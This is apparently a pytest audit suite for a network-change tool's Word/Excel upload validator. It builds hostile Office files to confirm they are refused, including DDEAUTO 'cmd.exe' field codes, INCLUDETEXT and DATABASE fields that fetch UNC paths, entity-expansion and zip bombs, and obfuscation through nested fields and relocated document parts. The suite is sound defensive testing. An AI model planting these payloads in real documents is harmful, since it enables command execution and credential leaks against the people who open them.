"""QA audit tests for WP-22 T5 (PR #103): upload safety and the Word/Excel change-table reader.

Every test here reproduces an audit finding in docs/qa/audits/WP-22-T05.md and passes after
the corresponding fix on this branch. All hostile files are built in memory; addresses are RFC 5737.
"""
from __future__ import annotations

import io
import json
import re
import subprocess
import sys
import zipfile
from pathlib import Path
from typing import Any

import openpyxl
import pytest

from gai.fcr.upload_check import UploadValidationError, validate_docx_bytes
from gai.netchange.tables import (
    TableImportError,
    insert_change_items_as_worker,
    read_change_table_bytes,
)
from gai.worker.allowlist import ALLOWED_SCRIPTS

ROOT = Path(__file__).resolve().parents[2]
FIXTURES = ROOT / "tests" / "fixtures" / "change_tables"
DOCX_FIXTURE = FIXTURES / "req04_l1_decommission_word.docx"
HEADERS = ["Switch", "Action", "Port", "VLAN", "VLAN Name", "Mode"]
GOOD = ["sw-acc-01", "create vlan", "", "10", "V10", ""]
PLAIN = (UploadValidationError, TableImportError)


def _xlsx(rows: list[list[object]], headers: list[str] = HEADERS) -> bytes:
    wb = openpyxl.Workbook()
    ws = wb.active
    assert ws is not None
    ws.append(headers)
    for row in rows:
        ws.append(row)
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def _members(data: bytes) -> dict[str, bytes]:
    zf = zipfile.ZipFile(io.BytesIO(data))
    return {info.filename: zf.read(info) for info in zf.infolist()}


def _zip(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, payload in members.items():
            zf.writestr(name, payload)
    return buf.getvalue()


def _patch(data: bytes, name: str, fn) -> bytes:  # type: ignore[no-untyped-def]
    members = _members(data)
    members[name] = fn(members[name])
    return _zip(members)


def _strip_decl(xml: bytes) -> bytes:
    return re.sub(rb"^<\?xml[^>]*\?>", b"", xml)


# --------------------------------------------------------------------------- AUDIT-T5-1 (S2)
def test_audit_t5_1_header_alias_collision_never_maps_silently() -> None:
    data = _xlsx(
        [["sw-old-01", "sw-new-01", "create vlan", "10", "V10"]],
        headers=["Hostname", "Switch", "Action", "VLAN", "VLAN Name"],
    )
    try:
        parsed = read_change_table_bytes(data, "dup.xlsx")
    except PLAIN:
        return
    assert parsed.warnings or all(r.status != "unconfirmed" for r in parsed.rows), [
        (r.status, r.params.get("device")) for r in parsed.rows
    ]


def test_audit_t5_1_distance_metric_collision_never_maps_silently() -> None:
    data = _xlsx(
        [["rtr-edge-01", "add route", "198.51.100.0/24", "192.0.2.1", "200", "5"]],
        headers=["Router", "Action", "Destination", "Next Hop", "Metric", "Distance"],
    )
    try:
        parsed = read_change_table_bytes(data, "dup.xlsx")
    except PLAIN:
        return
    assert parsed.warnings or all(r.status != "unconfirmed" for r in parsed.rows)


# --------------------------------------------------------------------------- AUDIT-T5-2 (S2)
_BILLION = (
    b'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">'
    b'<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]>'
)


@pytest.mark.parametrize(
    "part",
    ["word/document.xml", "word/styles.xml", "[Content_Types].xml", "docProps/core.xml", "word/settings.xml"],
)
def test_audit_t5_2_docx_entity_declarations_refused_in_every_part(part: str) -> None:
    data = _patch(DOCX_FIXTURE.read_bytes(), part, lambda x: _BILLION + _strip_decl(x))
    with pytest.raises(UploadValidationError, match="entity"):
        read_change_table_bytes(data, "hostile.docx")


# --------------------------------------------------------------------------- AUDIT-T5-3 (S2)
def _bad_styles_docx() -> bytes:
    return _patch(
        DOCX_FIXTURE.read_bytes(),
        "word/styles.xml",
        lambda _x: b'<w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        b"<oops></w:styles>",
    )


def _sst_out_of_range_xlsx() -> bytes:
    return _patch(
        _xlsx([GOOD]),
        "xl/worksheets/sheet1.xml",
        lambda x: re.sub(rb'<c r="E2"[^>]*>.*?</c>', b'<c r="E2" t="s"><v>999</v></c>', x, flags=re.S),
    )


def _column_only_merge_xlsx() -> bytes:
    return _patch(
        _xlsx([GOOD]),
        "xl/worksheets/sheet1.xml",
        lambda x: x.replace(b"</sheetData>", b'</sheetData><mergeCells><mergeCell ref="A:A"/></mergeCells>'),
    )


@pytest.mark.parametrize(
    ("name", "builder"),
    [
        ("bad-styles.docx", _bad_styles_docx),
        ("sst-oob.xlsx", _sst_out_of_range_xlsx),
        ("merge-a-a.xlsx", _column_only_merge_xlsx),
    ],
)
def test_audit_t5_3_malformed_files_refused_with_plain_error(name: str, builder) -> None:  # type: ignore[no-untyped-def]
    with pytest.raises(PLAIN):
        read_change_table_bytes(builder(), name)


def test_audit_t5_3_import_script_prints_no_traceback(tmp_path: Path) -> None:
    bad = tmp_path / "bad-styles.docx"
    bad.write_bytes(_bad_styles_docx())
    proc = subprocess.run(
        [sys.executable, str(ROOT / "scripts" / "fcr-change-items-import.py"), "--input", str(bad), "--dry-run"],
        cwd=ROOT,
        capture_output=True,
        text=True,
        timeout=60,
    )
    assert proc.returncode == 1
    assert "Traceback" not in proc.stderr, proc.stderr[-400:]


# --------------------------------------------------------------------------- AUDIT-T5-4 (S2)
def test_audit_t5_4_stale_dimension_does_not_drop_rows() -> None:
    rows = [GOOD, ["sw-core-01", "remove vlan", "", "30", "", ""]]
    data = _patch(
        _xlsx(rows),
        "xl/worksheets/sheet1.xml",
        lambda x: re.sub(rb'<dimension ref="[^"]+"/>', b'<dimension ref="A1:F2"/>', x),
    )
    try:
        parsed = read_change_table_bytes(data, "stale-dimension.xlsx")
    except PLAIN:
        return
    assert len(parsed.rows) == 2, [(r.kind, r.params.get("vlan_id")) for r in parsed.rows]


# --------------------------------------------------------------------------- AUDIT-T5-5 (S2)
def test_audit_t5_5_import_is_not_blindly_retried() -> None:
    # Import is idempotent per (fcr_id, file_sha256) via gai.worker_import_change_items /
    # gai.api_add_change_items (migration 0025; double-import verified in tests/db) and
    # --actor is blocked from worker args.
    class _FakeCursor:
        def fetchall(self) -> list[tuple[int, int, int]]:
            return [(1, 1, 1)]

    class _FakeConn:
        def __init__(self) -> None:
            self.calls: list[tuple[str, tuple[Any, ...]]] = []

        def execute(self, sql: str, params: tuple[Any, ...]) -> _FakeCursor:
            self.calls.append((sql, params))
            return _FakeCursor()

    parsed = read_change_table_bytes(_xlsx([GOOD]), "idempotent.xlsx")
    assert all(item["source_ref"].get("file_sha256") == parsed.file_sha256 for item in parsed.to_api_items())
    conn = _FakeConn()
    res = insert_change_items_as_worker(conn, 7, parsed)  # type: ignore[arg-type]
    assert res == [(1, 1, 1)]
    assert "gai.worker_import_change_items" in conn.calls[0][0]
    assert conn.calls[0][1][2] == parsed.file_sha256
    assert len(json.loads(conn.calls[0][1][1])) == 1
    assert "--actor" in ALLOWED_SCRIPTS["fcr-change-items-import.py"].blocked_flags


# --------------------------------------------------------------------------- AUDIT-T5-6 (S2)
def _field_docx(instr_xml: bytes, *, add_prefix: bool = False) -> bytes:
    def fn(x: bytes) -> bytes:
        if add_prefix:
            x = x.replace(
                b"<w:document ",
                b'<w:document xmlns:q="http://schemas.openxmlformats.org/wordprocessingml/2006/main" ',
                1,
            )
        return x.replace(b"</w:body>", instr_xml + b"</w:body>")

    return _patch(DOCX_FIXTURE.read_bytes(), "word/document.xml", fn)


def _run_field(body: bytes) -> bytes:
    return (
        b'<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r>' + body
        + b'</w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'
    )


@pytest.mark.parametrize(
    "data_factory",
    [
        lambda: _field_docx(_run_field(b'<w:instrText> &#73;NCLUDETEXT "\\\\198.51.100.7\\s\\a.docx" </w:instrText>')),
        lambda: _field_docx(_run_field(b'<w:instrText> &#x44;DEAUTO cmd.exe "/k calc" </w:instrText>')),
        lambda: _field_docx(_run_field(b'<q:instrText> DDEAUTO cmd.exe "/k calc" </q:instrText>'), add_prefix=True),
        lambda: _field_docx(b"<w:p><w:fldSimple w:instr=' INCLUDETEXT x '/></w:p>"),
    ],
    ids=["charref-includetext", "charref-ddeauto", "alt-prefix-ddeauto", "fldsimple-single-quote"],
)
def test_audit_t5_6_active_field_codes_refused(data_factory) -> None:  # type: ignore[no-untyped-def]
    with pytest.raises(UploadValidationError, match="field"):
        validate_docx_bytes(data_factory(), "fields.docx")


# --------------------------------------------------------------------------- AUDIT-T5-7 (S3)
def test_audit_t5_7_exactly_2000_data_rows_accepted() -> None:
    rows: list[list[object]] = [["sw-acc-01", "create vlan", "", str(10 + i), "V", ""] for i in range(2000)]
    parsed = read_change_table_bytes(_xlsx(rows), "2000-rows.xlsx")
    assert len(parsed.rows) == 2000


# --------------------------------------------------------------------------- AUDIT-T5-8 (S3)
def test_audit_t5_8_docx_zip_ratio_bomb_refused() -> None:
    members = _members(DOCX_FIXTURE.read_bytes())
    members["customXml/item9.xml"] = b"<a>" + b" " * (60 * 1024 * 1024) + b"</a>"
    with pytest.raises(UploadValidationError):
        validate_docx_bytes(_zip(members), "bomb.docx")


# --------------------------------------------------------------------------- AUDIT-T5-9 (S3)
@pytest.mark.parametrize("part", ["docProps/core.xml", "xl/styles.xml", "[Content_Types].xml"])
def test_audit_t5_9_utf16_doctype_refused(part: str) -> None:
    from gai.fcr.upload_check import validate_xlsx_bytes

    def to_utf16(x: bytes) -> bytes:
        body = _strip_decl(x).decode()
        return ('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE r [<!ENTITY a "x">]>' + body).encode("utf-16")

    data = _patch(_xlsx([GOOD]), part, to_utf16)
    with pytest.raises(UploadValidationError):
        validate_xlsx_bytes(data, "utf16.xlsx")


# --------------------------------------------------------------------------- AUDIT-T5-10 (S3)
def _cached_formula(x: bytes) -> bytes:
    return re.sub(
        rb'<c r="E2"[^>]*>.*?</c>',
        b'<c r="E2" t="str"><f>HYPERLINK("http://198.51.100.7/","V10")</f><v>V10</v></c>',
        x,
        flags=re.S,
    )


def _dot_target(data: bytes) -> bytes:
    members = _members(data)
    members["xl/worksheets/sheet1.xml"] = _cached_formula(members["xl/worksheets/sheet1.xml"])
    members["xl/_rels/workbook.xml.rels"] = members["xl/_rels/workbook.xml.rels"].replace(
        b'Target="/xl/worksheets/sheet1.xml"', b'Target="./worksheets/sheet1.xml"'
    )
    return _zip(members)


def _no_r_attr(data: bytes) -> bytes:
    return _patch(
        data,
        "xl/worksheets/sheet1.xml",
        lambda x: re.sub(rb'<c r="E2"[^>]*>.*?</c>', b'<c t="str"><f>1+1</f><v>V10</v></c>', x, flags=re.S),
    )


@pytest.mark.parametrize("mutate", [_dot_target, _no_r_attr], ids=["dot-target", "no-r-attr"])
def test_audit_t5_10_cached_formula_row_never_typed(mutate) -> None:  # type: ignore[no-untyped-def]
    parsed = read_change_table_bytes(mutate(_xlsx([GOOD])), "formula.xlsx")
    assert all(r.status != "unconfirmed" for r in parsed.rows), [r.status for r in parsed.rows]


# --------------------------------------------------------------------------- AUDIT-T5-11 (S3)
def test_audit_t5_11_hidden_content_is_flagged() -> None:
    wb = openpyxl.Workbook()
    ws = wb.active
    assert ws is not None
    ws.append(HEADERS)
    ws.append(GOOD)
    hidden = wb.create_sheet("h")
    hidden.sheet_state = "veryHidden"
    hidden.append(HEADERS)
    hidden.append(["sw-core-01", "remove vlan", "", "30", "", ""])
    buf = io.BytesIO()
    wb.save(buf)
    try:
        parsed = read_change_table_bytes(buf.getvalue(), "hidden.xlsx")
    except PLAIN:
        return
    hidden_rows = [r for r in parsed.rows if r.source_ref.get("sheet") == "h"]
    assert not hidden_rows or parsed.warnings or all(r.status != "unconfirmed" for r in hidden_rows)


# --------------------------------------------------------------------------- AUDIT-T5-12 (S3)
def test_audit_t5_12_nested_docx_table_not_silently_dropped() -> None:
    def tc(text: bytes) -> bytes:
        return b"<w:tc><w:p><w:r><w:t>" + text + b"</w:t></w:r></w:p></w:tc>"

    inner = (
        b"<w:tbl><w:tr>" + tc(b"Switch") + tc(b"Action") + tc(b"VLAN") + b"</w:tr><w:tr>"
        + tc(b"sw-core-09") + tc(b"remove vlan") + tc(b"30") + b"</w:tr></w:tbl><w:p/>"
    )

    def fn(x: bytes) -> bytes:
        i = x.index(b"sw-acc-03")
        j = x.index(b"</w:p>", i) + len(b"</w:p>")
        return x[:j] + inner + x[j:]

    data = _patch(DOCX_FIXTURE.read_bytes(), "word/document.xml", fn)
    try:
        parsed = read_change_table_bytes(data, "nested.docx")
    except PLAIN:
        return
    seen = any("sw-core-09" in " ".join(r.raw_cells.values()) for r in parsed.rows)
    assert seen or parsed.warnings


# --------------------------------------------------------------------------- AUDIT-T5-13 (S3)
def test_audit_t5_13_route_tag_under_tag_header_not_dropped() -> None:
    data = _xlsx(
        [["rtr-edge-01", "add route", "198.51.100.0/24", "192.0.2.1", "777"]],
        headers=["Router", "Action", "Destination", "Next Hop", "Tag"],
    )
    parsed = read_change_table_bytes(data, "route-tag.xlsx")
    row = parsed.rows[0]
    assert row.status != "unconfirmed" or row.params.get("tag") == 777


# =========================================================================== Re-audit, fix round 1
# Findings AUDIT-T5R-n from the re-audit of c68110f (docs/qa/audits/WP-22-T05.md). Every S1-S3
# finding has a strict xfail below; it must start passing (and lose its marker) with its fix.
_W = b'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
_BEGIN = b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
_SEP = b'<w:r><w:fldChar w:fldCharType="separate"/></w:r>'
_END = b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
_DDE_PARA = (
    b"<w:p>" + _BEGIN
    + b'<w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" </w:instrText></w:r>'
    + _SEP + b"<w:r><w:t>x</w:t></w:r>" + _END + b"</w:p>"
)


def _instr(text: bytes) -> bytes:
    return b'<w:r><w:instrText xml:space="preserve">' + text + b"</w:instrText></w:r>"


def _with_body_prefix(members: dict[str, bytes], name: str, extra: bytes) -> bytes:
    return members[name].replace(b"<w:body>", b"<w:body>" + extra, 1)


def _relocated_main_part(new_name: str, payload_fn) -> bytes:  # type: ignore[no-untyped-def]
    """Move the main document part to ``new_name`` (python-docx follows _rels/.rels) and keep a
    harmless ``word/document.xml`` so the required-structure check still passes."""
    m = _members(DOCX_FIXTURE.read_bytes())
    original = m["word/document.xml"]
    m[new_name] = payload_fn(original)
    folder, _, base = new_name.rpartition("/")
    m[f"{folder}/_rels/{base}.rels"] = m["word/_rels/document.xml.rels"].replace(
        b'Target="', b'Target="../word/' if not new_name.startswith("word/") else b'Target="'
    )
    m["[Content_Types].xml"] = m["[Content_Types].xml"].replace(
        b'PartName="/word/document.xml"', b'PartName="/' + new_name.encode() + b'"'
    ).replace(b"</Types>", b'<Override PartName="/word/document.xml" ContentType="application/xml"/></Types>')
    m["_rels/.rels"] = m["_rels/.rels"].replace(b'Target="word/document.xml"', b'Target="' + new_name.encode() + b'"')
    m["_rels/.rels"] = m["_rels/.rels"].replace(b'Target="/word/document.xml"', b'Target="/' + new_name.encode() + b'"')
    return _zip(m)


# --------------------------------------------------------------------------- AUDIT-T5R-1 (S2)
@pytest.mark.xfail(
    strict=True,
    reason="AUDIT-T5R-1: field/DTD/table checks only look at word/*.xml; a main document part "
    "relocated or renamed via _rels/.rels is loaded by python-docx (and Word) unchecked",
)
@pytest.mark.parametrize(
    ("new_name", "payload"),
    [
        ("main/document.xml", lambda x: x.replace(b"<w:body>", b"<w:body>" + _DDE_PARA, 1)),
        ("word/document.bin", lambda x: x.replace(b"<w:body>", b"<w:body>" + _DDE_PARA, 1)),
        ("word/document.bin", lambda x: b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "b">]>' + _strip_decl(x)),
    ],
    ids=["dde-main-outside-word", "dde-main-dot-bin", "doctype-main-dot-bin"],
)
def test_audit_t5r_1_relocated_main_document_part_is_checked(new_name: str, payload) -> None:  # type: ignore[no-untyped-def]
    data = _relocated_main_part(new_name, payload)
    with pytest.raises(PLAIN):
        read_change_table_bytes(data, "relocated.docx")
    with pytest.raises(UploadValidationError):
        validate_docx_bytes(data, "relocated.docx")


# --------------------------------------------------------------------------- AUDIT-T5R-2 (S2)
_NESTED_QUOTE_DDE = (
    b"<w:p>" + _BEGIN + _BEGIN + _instr(b" QUOTE 68 68 69 65 85 84 79 ") + _SEP
    + b"<w:r><w:t>DDEAUTO</w:t></w:r>" + _END
    + _instr(b' c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" ') + _SEP + _END + b"</w:p>"
)
_SPLIT_BY_NESTED = (
    b"<w:p>" + _BEGIN + _instr(b" INCLU") + _BEGIN + _instr(b' SET x "" ') + _SEP + _END
    + _instr(b'DETEXT "\\\\\\\\198.51.100.7\\\\s\\\\a.docx" ') + _SEP + _END + b"</w:p>"
)
_DATABASE_UNC = (
    b"<w:p>" + _BEGIN + _instr(b' DATABASE \\d "\\\\\\\\198.51.100.7\\\\s\\\\x.mdb" \\s "select 1" ')
    + _SEP + _END + b"</w:p>"
)


@pytest.mark.xfail(
    strict=True,
    reason="AUDIT-T5R-2: field-code blocklist misses nested-field obfuscation (QUOTE char codes, "
    "instruction split by a nested field) and DATABASE; use an allowlist of field names and refuse "
    "nested fields inside an instruction",
)
@pytest.mark.parametrize(
    "para",
    [_NESTED_QUOTE_DDE, _SPLIT_BY_NESTED, _DATABASE_UNC],
    ids=["nested-quote-ddeauto", "split-by-nested-field", "database-unc"],
)
def test_audit_t5r_2_obfuscated_or_unlisted_active_fields_refused(para: bytes) -> None:
    m = _members(DOCX_FIXTURE.read_bytes())
    m["word/document.xml"] = _with_body_prefix(m, "word/document.xml", para)
    with pytest.raises(UploadValidationError):
        validate_docx_bytes(_zip(m), "fields.docx")


# --------------------------------------------------------------------------- AUDIT-T5R-3 (S2)
@pytest.mark.xfail(
    strict=True,
    reason="AUDIT-T5R-3: validate_docx_bytes (also used by /fcrs/upload and /fcrs/preview-word) now "
    "applies change-table cell limits to every Word FCR; a firewall FCR with > 4096 chars in one cell "
    "is refused (regression against main)",
)
def test_audit_t5r_3_word_fcr_upload_with_long_cell_not_refused() -> None:
    from docx import Document

    doc = Document()
    doc.add_paragraph("Firewall change request")
    table = doc.add_table(rows=2, cols=4)
    for i, h in enumerate(["Source", "Destination", "Port", "Action"]):
        table.rows[0].cells[i].text = h
    table.rows[1].cells[0].text = ", ".join(f"198.51.100.{i % 254 + 1}/32" for i in range(300))
    table.rows[1].cells[1].text = "203.0.113.10"
    table.rows[1].cells[2].text = "tcp/443"
    table.rows[1].cells[3].text = "permit"
    buf = io.BytesIO()
    doc.save(buf)
    validate_docx_bytes(buf.getvalue(), "FCR-0001.docx")


# --------------------------------------------------------------------------- AUDIT-T5R-4 (S3)
@pytest.mark.xfail(
    strict=True,
    reason="AUDIT-T5R-4: recursive _walk in _check_docx_active_fields_and_altchunk raises "
    "RecursionError on ~1,800 nested elements; the API routes catch only UploadValidationError (HTTP 500)",
)
def test_audit_t5r_4_deeply_nested_docx_gives_plain_refusal_or_passes() -> None:
    m = _members(DOCX_FIXTURE.read_bytes())
    depth = 900
    deep = b"<w:p>" + b"<w:sdt><w:sdtContent>" * depth + b"</w:sdtContent></w:sdt>" * depth + b"</w:p>"
    m["word/document.xml"] = _with_body_prefix(m, "word/document.xml", deep)
    try:
        validate_docx_bytes(_zip(m), "deep.docx")
    except UploadValidationError:
        pass


# --------------------------------------------------------------------------- AUDIT-T5R-5 (S3)
def _two_sheet_formula_xlsx(second_sheet_name: bytes) -> bytes:
    wb = openpyxl.Workbook()
    ws = wb.active
    assert ws is not None
    ws.title = "Changes"
    ws.append(HEADERS)
    ws.append(GOOD)
    other = wb.create_sheet("Other")
    other.append(HEADERS)
    other.append(["sw-acc-02", "remove vlan", "", "40", "", ""])
    buf = io.BytesIO()
    wb.save(buf)
    m = _members(buf.getvalue())
    m["xl/worksheets/sheet1.xml"] = _cached_formula(m["xl/worksheets/sheet1.xml"])
    m["xl/workbook.xml"] = m["xl/workbook.xml"].replace(b'name="Other"', b'name="' + second_sheet_name + b'"')
    return _zip(m)


@pytest.mark.xfail(
    strict=True,
    reason="AUDIT-T5R-5: duplicate sheet names make the reader import the first sheet twice, drop the "
    "second sheet and lose the cached-formula flag (metadata keyed by sheet name)",
)
def test_audit_t5r_5_duplicate_sheet_names_refused_or_read_correctly() -> None:
    data = _two_sheet_formula_xlsx(b"Changes")
    try:
        parsed = read_change_table_bytes(data, "dup-sheets.xlsx")
    except PLAIN:
        return
    hosts = [" ".join(r.raw_cells.values()) for r in parsed.rows]
    assert any("sw-acc-02" in h for h in hosts), hosts
    assert all(r.status != "unconfirmed" for r in parsed.rows if "sw-acc-01" in " ".join(r.raw_cells.values()))


# --------------------------------------------------------------------------- AUDIT-T5R-6 (S3)
@pytest.mark.xfail(
    strict=True,
    reason="AUDIT-T5R-6: the checks read xl/workbook.xml by fixed name, openpyxl reads the part the "
    "content types name as the workbook; a relocated workbook hides cached formulas (row typed)",
)
def test_audit_t5r_6_relocated_workbook_part_keeps_formula_flag() -> None:
    m = _members(_xlsx([GOOD]))
    m["xl/worksheets/sheet1.xml"] = _cached_formula(m["xl/worksheets/sheet1.xml"])
    m["xl/wb2.xml"] = m["xl/workbook.xml"]
    m["xl/_rels/wb2.xml.rels"] = m["xl/_rels/workbook.xml.rels"]
    m["xl/workbook.xml"] = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets/></workbook>'
    )
    m["[Content_Types].xml"] = m["[Content_Types].xml"].replace(
        b'PartName="/xl/workbook.xml"', b'PartName="/xl/wb2.xml"'
    ).replace(b"</Types>", b'<Override PartName="/xl/workbook.xml" ContentType="application/xml"/></Types>')
    m["_rels/.rels"] = m["_rels/.rels"].replace(b'Target="xl/workbook.xml"', b'Target="xl/wb2.xml"')
    try:
        parsed = read_change_table_bytes(_zip(m), "relocated-wb.xlsx")
    except PLAIN:
        return
    assert all(r.status != "unconfirmed" for r in parsed.rows), [r.status for r in parsed.rows]


# --------------------------------------------------------------------------- AUDIT-T5R-7 (S3)
@pytest.mark.xfail(
    strict=True,
    reason="AUDIT-T5R-7: rows with ht=0 customHeight=1, sheets with zeroHeight=1 and columns with "
    "width=0 are invisible in Excel but not flagged hidden",
)
@pytest.mark.parametrize(
    "mutate",
    [
        lambda x: x.replace(b'<row r="2"', b'<row r="2" ht="0" customHeight="1"', 1),
        lambda x: x.replace(b"<sheetData>", b'<sheetFormatPr defaultRowHeight="15" zeroHeight="1"/><sheetData>', 1),
        lambda x: x.replace(b"<sheetData>", b'<cols><col min="1" max="6" width="0" customWidth="1"/></cols><sheetData>', 1),
    ],
    ids=["row-height-0", "zero-height-sheet", "col-width-0"],
)
def test_audit_t5r_7_zero_size_rows_and_columns_flagged_hidden(mutate) -> None:  # type: ignore[no-untyped-def]
    data = _patch(_xlsx([GOOD]), "xl/worksheets/sheet1.xml", mutate)
    parsed = read_change_table_bytes(data, "zero-size.xlsx")
    assert parsed.warnings
    assert all(r.source_ref.get("hidden") for r in parsed.rows)


# --------------------------------------------------------------------------- AUDIT-T5R-8/9 (S3)
def _latest_function_sql(name: str) -> str:
    versions = sorted((ROOT / "db" / "migrations" / "versions").glob("*.py"))
    body = ""
    for path in versions:
        text = path.read_text(encoding="utf-8")
        upgrade = text.split("DOWNGRADE_SQL", 1)[0]
        for m in re.finditer(rf"CREATE OR REPLACE FUNCTION gai\.{name}\(.*?\n\$\$;", upgrade, flags=re.S):
            body = m.group(0)
    assert body, name
    return body


@pytest.mark.xfail(
    strict=True,
    reason="AUDIT-T5R-8: gai.worker_import_change_items adds items to cancelled/completed/rejected/"
    "rolled_back FCRs (worker_write_plan refuses closed FCRs, AUDIT-T3-7)",
)
def test_audit_t5r_8_worker_import_refuses_closed_fcr() -> None:
    body = _latest_function_sql("worker_import_change_items")
    assert re.search(r"'cancelled'.*'completed'.*'rejected'.*'rolled_back'", body, flags=re.S)


@pytest.mark.xfail(
    strict=True,
    reason="AUDIT-T5R-9: gai.worker_import_change_items has no item-count / payload-size limit and "
    "builds the audit payload quadratically (5,000 items 39 s, 20,000 > 7 min under the FCR lock)",
)
def test_audit_t5r_9_worker_import_bounds_items() -> None:
    body = _latest_function_sql("worker_import_change_items")
    assert "jsonb_array_length(p_items) >" in body
    assert "octet_length(p_items::text) >" in body


# --------------------------------------------------------------------------- AUDIT-T5-15 residual
def test_audit_t5_15_leading_whitespace_formula_in_note_column_not_typed() -> None:
    """Kills mutant M1 (is_formula_like_cell without lstrip): Note is a meta column, so only the
    formula check can stop this otherwise valid row."""
    data = _xlsx(
        [["sw-acc-01", "remove vlan", "30", "  =1+1"], ["sw-acc-01", "remove vlan", "31", "\n@SUM(A1)"]],
        headers=["Switch", "Action", "VLAN", "Note"],
    )
    parsed = read_change_table_bytes(data, "note-formula.xlsx")
    assert [r.status for r in parsed.rows] == ["not_understood", "not_understood"]
